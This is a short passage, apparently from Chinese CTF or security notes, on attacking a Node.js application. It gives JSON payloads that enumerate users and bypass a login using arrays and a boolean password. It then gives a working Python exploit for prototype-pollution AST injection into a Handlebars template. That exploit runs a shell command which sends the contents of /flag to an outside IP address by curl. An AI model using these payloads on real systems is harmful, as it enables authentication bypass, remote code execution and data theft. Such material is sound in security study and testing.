他会直接去寻找val.raplace这个函数，找不到返回报错

#### 利用方式

1.枚举用户

```
{"username":[0,1,2,30,50,100],"password":"secretpassword"}
```

这里会报错，就可以探测存在的用户了

2.绕过密码

> {“username”:[0],”password”:true}

查询的时候用0 的身份和true的密码登录了

### 2.AST注入

```
import json
import requests

payload = """
{
"evil":{"__proto__":{"type": "Program","body": [{
        "type": "MustacheStatement",
        "path": 0,
        "params": [{
            "type": "NumberLiteral",
            "value": "process.mainModule.require('child_process').execSync(`curl http://1.12.48.9:8081/$(cat /flag)`)"
        }],
        "loc": {
            "start": 0,
            "end": 0
        }
    }]
    }}}
"""

url = "http://59.110.125.41:34381"
requests.post(url + "/clearposts", json=json.loads(payload))
```

打就好了
